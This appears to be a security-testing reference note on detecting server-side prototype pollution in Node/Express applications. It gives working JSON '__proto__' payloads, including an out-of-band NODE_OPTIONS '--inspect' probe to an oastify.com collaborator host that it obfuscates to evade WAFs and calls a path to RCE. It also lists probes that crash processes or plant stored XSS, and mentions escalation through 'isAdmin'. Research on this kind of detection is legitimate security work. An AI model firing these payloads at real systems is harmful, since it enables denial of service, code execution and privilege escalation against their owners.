# Server-side prototype pollution (SSPP): safe black-box detection

SSPP is hard to detect because you cannot inspect the object, the pollution **persists for the entire
Node process lifetime** (no refresh to reset), and polluting real properties often **breaks the app or
crashes the process (DoS)**. So detection must be non-destructive and ideally reversible. This is the
heart of Gareth Heyes' research and the PortSwigger SSPP Scanner.

## Where to inject
A POST/PUT (or any) endpoint that merges a JSON body into an object. Send your normal body plus:
```
"__proto__": { "PROBE_PROPERTY": PROBE_VALUE }
```
(or the `constructor.prototype` variant if `__proto__` is filtered). The merge pollutes the global
`Object.prototype`.

## DO NOT use these on targets you do not own (they DoS or stick)
- `encoding` - passed to StringDecoder with an invalid charset; **crashes the whole process**.
- Object constructor / `Object.keys` override - throws exceptions across modules.
- `expect` - forces a permanent 417; cannot be switched off (the check runs before you can re-pollute).
- `body`+`_body` overwrite - makes Express serve HTML and reflect `_body` (stored XSS) but the payload
  is served permanently = destructive.
Use the `defineProperty` trace trick to learn where a property is read while testing locally:
`Object.defineProperty(Object.prototype,'expect',{get(){console.trace();return 1337}})`.

## SAFE probes (reversible, no reflection needed)
- **JSON spaces** (Express `json spaces`) - pollute it and any JSON response's indentation changes;
  reset to the default to turn it off. No reflected parameter needed. (Fixed in Express > 4.17.3, so
  a positive result also dates the server.) In Burp view the RAW tab to see the indentation.
- **Status code override** (Node `http-errors`) - trigger an error, note the status, pollute `status`
  with an obscure code in the 400-599 range (outside that Node forces 500), trigger again, watch it
  flip (e.g. 510 Not Extended).
- **OPTIONS / HEAD** - pollute `head` so Express' router omits HEAD from the `Allow` list in an OPTIONS
  response.
- **Exposed headers** (needs the CORS module) - pollute `exposedHeaders` (array); it is reflected in
  `Access-Control-Expose-Headers` on every response.
- **Immutable-prototype generic test** - assigning a non-object to a prototype is a no-op, assigning an
  object to `Object.prototype` throws: compare `({}).__proto__.__proto__={}` (throws) vs `="x"` (no-op)
  behavior differences a library exposes.

## SAFE probes that need a reflected value
- **Charset UTF-7** - put a UTF-7 string in a reflected property (`foo` = `+AGYAbwBv-`), then pollute
  `__proto__["content-type"]="application/json; charset=utf-7"`; the string decodes in the response
  (Node's `_addHeaderLine` drops the real Content-Type because the inherited property is already
  "defined").
- **Parameter limit / ignore-query-prefix / allow-dots** (qs options) - pollute and observe a reflected
  parameter being dropped / a `?` in a param name ignored / dotted names becoming nested objects.
- **JSON reflection** - (a) send keys `__proto__` and `__proto__x`; if only the latter reflects, the
  app has PP-capable object reflection; (b) Lodash excluded-property: pollute a key, then send that key
  plus an unrelated key as own properties; only the unrelated one reflects (Lodash's `key in object`
  check is true for the polluted prototype key).

## OAST probe (safe detection AND the start of RCE, in one)
If any `child_process` sink exists anywhere on the app (often fired asynchronously to your request),
this both detects SSPP and proves exploitability:
```
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=ID\"\".oastify\"\".com"}}
```
A DNS/HTTP hit to your Collaborator confirms it. The `""` double-quotes obfuscate the host to dodge WAF
hostname scrapers and work on Mac/Windows/Linux. Controlling `--inspect` alone is RCE via a devtools
connection (no shell-command injection needed). This is the bridge to `server-side-rce-gadgets.md`.

## Property reflection (the simplest detector)
Many update endpoints echo the new object as JSON. Because a `for...in` loop walks inherited enumerable
properties, `{"__proto__":{"foo":"bar"}}` makes `"foo":"bar"` appear in the response. (Built-in
non-enumerable props do not show.) The same update feature is then your privilege-escalation gadget
(add `isAdmin`/`roleid` to your own user).

## Engine fingerprinting (bonus)
Reflecting a valid JS property name like `constructor` can leak `function Object() { [native code] }`,
confirming a JS engine; probe `toString/valueOf/hasOwnProperty` vs `xtoString/...` to tell JS apart,
`toSource/__iterator__` for Rhino.
